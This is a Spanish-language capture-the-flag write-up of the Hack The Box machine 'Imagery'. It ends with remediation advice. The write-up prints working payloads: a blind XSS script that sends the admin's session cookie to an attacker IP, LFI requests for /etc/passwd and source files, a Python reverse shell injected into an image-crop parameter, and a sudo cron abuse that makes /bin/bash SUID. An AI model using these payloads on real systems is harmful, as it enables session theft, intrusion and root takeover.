---
title: "Imagery — HTB Writeup"
description: Blind XSS, LFI, command injection y abuso de sudo (charcol) en una máquina Linux de HTB
pubDate: 2026-12-20
heroImage: ../../assets/imageryimage.png
category: Writeup
tags:
  - Imagery
  - HTB
  - Linux
  - Blind XSS
  - LFI
  - Command Injection
  - Session Hijacking
  - sudo
  - Privilege Escalation
draft: false
locked: false
---

Imagery es una máquina **Linux** de Hack The Box que gira en torno a una galería de imágenes escrita en **Flask**. La cadena de ataque arranca con la función de **reporte de bugs**, que permite robar la sesión de un administrador; de ahí se obtienen hashes de usuarios, se consigue ejecución de comandos como el usuario `web`, se salta a `mark` crackeando un backup cifrado, y finalmente se escala a **root** abusando de una herramienta de backup propia (`charcol`) permitida por `sudo`.

## 1. Reconocimiento

### Escaneo de puertos

```bash
nmap -p- --open 10.129.242.164 -n -Pn -vvv -sV -oA initscan
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.7p1 Ubuntu 7ubuntu4.3 (Ubuntu Linux; protocol 2.0)
8000/tcp open  http    Werkzeug httpd 3.1.3 (Python 3.12.7)
```

Solo dos puertos: **SSH** y un servidor web en el **8000**. El `Werkzeug httpd` nos confirma que es una aplicación **Flask (Python)** — dato importante, porque la gestión de sesiones de Flask (cookies firmadas) será protagonista más adelante.

Añadimos el host al `/etc/hosts`:

```bash
echo "10.129.242.164 imagery.htb" | sudo tee -a /etc/hosts
```

### La aplicación web

La app, **Imagery**, es una galería de imágenes personal: permite registrarse, iniciar sesión, subir imágenes (desde el dispositivo o **vía enlace web**) y verlas en una galería privada.

![Portada de Imagery](images_imagery/01-home.png)

El registro es libre, así que creamos una cuenta y entramos.

![Registro exitoso](images_imagery/02-register.png)

![Login](images_imagery/03-login.png)

![Galería vacía tras iniciar sesión](images_imagery/04-gallery.png)

El detalle clave está en el **footer**: un enlace **"Report Bug"**. Esta función es la puerta de entrada.

![Enlace "Report Bug" en el footer](images_imagery/05-report-bug.png)

## 2. Foothold — Blind XSS en "Report Bug" → robo de sesión

La función **Report Bug** guarda un reporte que **un administrador revisa después** desde su panel. Como el contenido del reporte se renderiza en el navegador del admin **sin sanear**, es vulnerable a un **Blind XSS**: no vemos el resultado nosotros, sino que el payload se ejecuta "a ciegas" en la sesión de la víctima cuando revisa el reporte.

### Confirmar el XSS a ciegas

Levantamos un servidor HTTP para recibir las devoluciones de llamada:

```bash
python3 -m http.server 80
```

Y en el formulario inyectamos una sonda en **ambos campos** (Bug Name y Bug Details), con una etiqueta `<img>` que apunta a nuestro servidor:

- **Bug Name:** `"><img src="http://10.10.14.67/bugname">`
- **Bug Details:** `"><img src="http://10.10.14.67/bugdetails">`

![Blind XSS inyectado en el formulario Report a Bug](images_imagery/06-blind-xss.png)

Al poco rato, el admin revisa el reporte y su navegador intenta cargar nuestras imágenes. Lo confirmamos en los logs del servidor:

```
10.129.242.164 - - [20/Dec/2026 11:58:11] "GET /bugname HTTP/1.1" 404 -
10.129.242.164 - - [20/Dec/2026 11:58:11] "GET /bugdetails HTTP/1.1" 404 -
```

Ambos campos ejecutan HTML en el contexto del administrador. **Blind XSS confirmado.**

### Robar la cookie de sesión

Cambiamos la sonda por un payload que **lea `document.cookie` y lo exfiltre** codificado en Base64 hacia nuestro servidor:

```html
"><script>new Image().src="http://10.10.14.67/c="+btoa('session='+document.cookie)</script>
```

Cuando el admin revisa el reporte, recibimos su cookie:

```
GET /c=c2Vzc2lvbj0uZUp3OWpiRU9nekFNUlBfRmM0VUVaY3BF...
```

La decodificamos:

```bash
echo "c2Vzc2lvbj0..." | base64 -d
session=.eJw9jbEOgzAMRP_F...aygLeA.1jshx4XpjpJUafIo7zBxtvcUVcg
```

Es la **cookie de sesión de Flask** del administrador (el prefijo `.eJw...` es una sesión de Flask firmada y comprimida con zlib). Que la cookie sea legible desde `document.cookie` confirma que **no tiene el flag `HttpOnly`** — se ve claramente en el inspector del navegador:

![La cookie de sesión sin el flag HttpOnly](images_imagery/07-httponly-false.png)

La cargamos en nuestro navegador (o en Burp) y ya navegamos como **admin**.

## 3. Panel de administración y LFI en "Download Log"

Cargamos la cookie robada (DevTools → Storage, o Burp) y recargamos: aparece un nuevo enlace **Admin Panel**. Ya operamos como administrador.

![El panel de administración aparece con la cookie robada](images_imagery/08-admin-panel.png)

El panel tiene **User Management** (cada usuario con un botón **Download Log**) y una sección de reportes de bugs.

![User Management en el panel de administración](images_imagery/09-user-management.png)

"Download Log" solo descarga el log de inicio de sesión del propio admin — poco útil a primera vista. Pero interceptando en Burp vemos cómo arma la petición:

```http
GET /admin/get_system_log?log_identifier=admin%40imagery.htb.log
```

![La petición de Download Log en Burp](images_imagery/10-download-log.png)

El parámetro `log_identifier` se usa para construir la ruta del archivo a leer. Probamos un **path traversal** apuntando a un archivo del sistema:

```http
GET /admin/get_system_log?log_identifier=/etc/passwd
```

Y la app devuelve `/etc/passwd`. **LFI confirmado: lectura arbitraria de archivos** con los privilegios del usuario `web`.

![LFI leyendo /etc/passwd](images_imagery/11-lfi-passwd.png)

Con esto leemos el código fuente para entender la app. En `app.py` confirmamos los blueprints y, de paso, **por qué funcionó el XSS**: `SESSION_COOKIE_HTTPONLY = False`.

```http
GET /admin/get_system_log?log_identifier=/home/web/web/app.py
```

![Código de app.py vía LFI](images_imagery/12-lfi-apppy.png)

En `config.py` vemos que la base de datos vive en `db.json`:

```http
GET /admin/get_system_log?log_identifier=/home/web/web/config.py
```

![config.py: DATA_STORE_PATH = db.json](images_imagery/13-lfi-configpy.png)

Y leemos la base de datos directamente:

```http
GET /admin/get_system_log?log_identifier=/home/web/web/db.json
```

![db.json con los usuarios y sus hashes](images_imagery/14-lfi-dbjson.png)

Ahí están los usuarios con sus **hashes MD5**:

| Usuario | Hash MD5 | Rol |
| --- | --- | --- |
| admin@imagery.htb | `5d9c1d507a3f76af1e5c97a3ad1eaa31` | Admin |
| testuser@imagery.htb | `2c65c8d7bfbca32a3ed42596192384f6` | Testuser |

> **Nota:** el LFI también permite leer `/proc/self/environ`, que filtra un `CRON_BYPASS_TOKEN`. Lo anotamos, aunque la ruta que seguimos no lo necesita.

### Crackeo de hashes

Guardamos los hashes y los pasamos por John con `rockyou`:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt testuser_hash.txt --format=raw-md5
```

```
iambatman        (?)
1g 0:00:00:00 DONE ... Session completed.
```

El hash de **testuser** cae: la contraseña es **`iambatman`**. (El de `admin` no salió con rockyou, pero no hará falta.)

## 4. RCE — command injection en el transform de imágenes

Leyendo `api_edit.py` por el LFI encontramos la pieza clave: un endpoint de **transformación de imágenes** que usa `subprocess` y está **restringido a cuentas testuser**:

```http
GET /admin/get_system_log?log_identifier=/home/web/web/api_edit.py
```

```python
@bp_edit.route('/apply_visual_transform', methods=['POST'])
def apply_visual_transform():
    if not session.get('is_testuser_account'):
        return jsonify({'success': False, 'message': 'Feature is still in development.'}), 403
    ...
```

![Código de api_edit.py: apply_visual_transform](images_imagery/15-lfi-apieditpy.png)

Por eso crackeamos el hash de **testuser**: necesitamos una sesión testuser para llegar a esta función. Iniciamos sesión como `testuser@imagery.htb` con la contraseña `iambatman`.

![Login como testuser](images_imagery/16-login-testuser.png)

Subimos una imagen cualquiera (la galería la necesita para poder transformarla):

![Subir imagen](images_imagery/17-upload.png)

![Imagen en la galería](images_imagery/18-gallery-kali.png)

En el menú de la imagen aparece **Transform Image**:

![Menú: Transform Image](images_imagery/19-transform-menu.png)

La operación "Crop" envía un POST a `/apply_visual_transform` con los parámetros `x`, `y`, `width`, `height`:

![Visual Image Transformation (Crop)](images_imagery/20-transform-crop.png)

Interceptamos la petición normal en Burp:

```json
POST /apply_visual_transform
{
  "imageId": "887523ae-ddbc-4156-b05c-d04e14894304",
  "transformType": "crop",
  "params": { "x": 0, "y": 0, "width": 738, "height": 414 }
}
```

![Petición normal del crop en Burp](images_imagery/21-burp-crop.png)

Los parámetros del crop se pasan a un comando del sistema **sin sanear**. Inyectamos una **reverse shell en el campo `width`**, cerrando el valor con `;` y comentando el resto con `#`:

```json
"width": "800;python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"10.10.14.67\",5090));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"/bin/bash\")' #",
```

![Inyección de comandos en el campo width](images_imagery/22-burp-injection.png)

Con el listener puesto, recibimos la shell como el usuario **`web`**:

```bash
nc -nlvp 5090
```

```
connect to [10.10.14.67] from (UNKNOWN) [10.129.242.164] 51910
web@Imagery:~/web$
```

![Reverse shell como web](images_imagery/23-shell-web.png)

Estabilizamos la shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z -> stty raw -echo; fg -> reset
```

## 5. Movimiento lateral — `web` → `mark`

Enumerando el sistema como `web`, encontramos un backup en `/var/backup`:

```bash
web@Imagery:~/web$ ls -la /var/backup
-rw-rw-r-- 1 root root 23054471 Aug  6  2024 web_20250806_120723.zip.aes
```

El `.aes` indica cifrado. Para trabajarlo a fondo lo traemos a nuestra máquina: levantamos un servidor HTTP en el target y lo descargamos con `wget`:

```bash
# en el target (como web)
python3 -m http.server 9090

# en nuestra máquina
wget http://10.129.242.164:9090/web_20250806_120723.zip.aes
file web_20250806_120723.zip.aes
# AES encrypted data, version 2, created by "pyAesCrypt 6.1.1"
```

Está cifrado con **pyAesCrypt**. Montamos un entorno virtual e instalamos la librería:

```bash
virtualenv env && source env/bin/activate
pip3 install pyAesCrypt
```

Con un pequeño script propio en Python (`decrypt.py`) que prueba las contraseñas de `rockyou` contra el archivo y lo descifra, rompemos el cifrado:

```bash
python3 decrypt.py web_20250806_120723.zip.aes /usr/share/wordlists/rockyou.txt -t 100
# [+] PASSWORD: 'bestfriends'
# [+] Descifrado -> web_20250806_120723.zip (23054173 bytes)
```

![decrypt.py rompe el AES: contraseña 'bestfriends'](images_imagery/24-decrypt-bestfriends.png)

La contraseña del backup es **`bestfriends`**. Lo descomprimimos:

```bash
unzip web_20250806_120723.zip
```

![El zip descifrado en la carpeta de trabajo](images_imagery/25-ls-zip.png)

Dentro hay una copia **antigua** del código de la app y, lo importante, un **`db.json` viejo**:

![Contenido del backup: db.json](images_imagery/26-ls-web.png)

Ese `db.json` antiguo conserva credenciales que ya **no están en el db.json en producción** — en particular, el usuario **`mark`**:

![db.json viejo con el usuario mark](images_imagery/27-old-dbjson-mark.png)

| Usuario | Hash MD5 |
| --- | --- |
| mark@imagery.htb | `01c3d2e5bdaf6134cec0a367cf53e535` |

Crackeamos el hash de `mark` con John y `rockyou`:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt mark_hash.txt --format=raw-md5
```

```
supersmash        (?)
1g 0:00:00:00 DONE (2026-12-20 17:21) ... Session completed.
```

![John crackea el hash de mark: supersmash](images_imagery/28-john-mark.png)

La contraseña de `mark` es **`supersmash`**. Saltamos de usuario y leemos la flag de usuario, en **`/home/mark/user.txt`**:

```bash
web@Imagery:~/web$ su mark
Password: supersmash
mark@Imagery:/home/web/web$ cat /home/mark/user.txt
```

**Lección:** un backup cifrado con contraseña débil que, además, conserva **credenciales antiguas** ya retiradas de producción.

## 6. Escalada de privilegios — `mark` → root (sudo + charcol)

Revisamos qué puede ejecutar `mark` con `sudo`:

```bash
mark@Imagery:/home/web/web$ sudo -l
User mark may run the following commands on Imagery:
    (ALL) NOPASSWD: /usr/local/bin/charcol
```

`charcol` es una herramienta de **backup propia** ("Charcol The Backup Suit"), ejecutable como **root** sin contraseña. Tiene un shell interactivo y, lo importante, una función de **tareas automáticas (cron)**: `auto add`.

### Reset de la aplicación

El binario pide una "master passphrase" que no conocemos, pero incluye una opción de **reset** que solo requiere la contraseña **del sistema** de `mark` (que ya tenemos, `supersmash`):

```bash
sudo /usr/local/bin/charcol -R
# System password verification required...
# Enter system password for user 'mark': supersmash
# [INFO] Application password has been reset to default.
```

Tras el reset, configuramos una nueva app password + master passphrase y entramos al shell:

```bash
sudo /usr/local/bin/charcol shell
charcol>
```

### Abuso de "auto add" para SUID

La función `auto add` crea una tarea cron **ejecutada por root** (charcol corre como root) y, según su propia ayuda, **no valida la seguridad del comando**. Programamos un job que ponga el bit **SUID** a `/bin/bash`:

```bash
charcol> auto add --schedule "* * * * *" --command "/bin/bash -c 'chmod u+s /bin/bash'" --name "pwn"
# [INFO] Cron line added: * * * * * CHARCOL_NON_INTERACTIVE=true /bin/bash -c 'chmod u+s /bin/bash'
```

Esperamos un minuto a que el cron se ejecute y verificamos:

```bash
mark@Imagery:/home/web/web$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1474768 Oct 26  2024 /bin/bash
```

`/bin/bash` ya es **SUID root**. Lanzamos una shell que conserve privilegios y leemos la flag de root, en **`/root/root.txt`**:

```bash
mark@Imagery:/home/web/web$ bash -p
bash-5.2# cat /root/root.txt
```

**root.** 🎉

## 7. Remediación

- **Report Bug / sesión:** no ejecutar contenido de reportes en el contexto del administrador; aislar la revisión (sin cookies de sesión), sanear la entrada y marcar las cookies como `HttpOnly` para que un XSS no pueda leerlas.
- **LFI en "Download Log":** nunca construir rutas de archivo con entrada del usuario; validar `log_identifier` contra una lista blanca y resolver la ruta dentro de un directorio permitido (impide el path traversal a `/etc/passwd`, código fuente y `db.json`).
- **Hashes:** no exponer hashes de usuarios por la app/API; usar un algoritmo lento con sal (bcrypt/argon2), nunca MD5.
- **Transformación de imágenes:** no pasar entrada del usuario a `subprocess`/shell; usar APIs de biblioteca y, si hay que llamar a un binario, pasar argumentos como lista sin shell.
- **Backups:** no dejar backups accesibles que conserven credenciales antiguas; cifrarlos con contraseñas fuertes y restringir su acceso.
- **sudo + charcol:** una herramienta ejecutable como root sin contraseña que permite correr comandos arbitrarios (cron) equivale a dar root. Si debe existir, restringir qué comandos acepta y no correrla como root.

## Cierre

Imagery encadena fallos web (robo de sesión del admin por XSS, LFI y command injection) con un backup descuidado y un `sudo` mal diseñado. El patrón se repite en entornos reales: **la cadena importa más que la vuln individual** — ningún paso por sí solo da root, pero juntos sí.
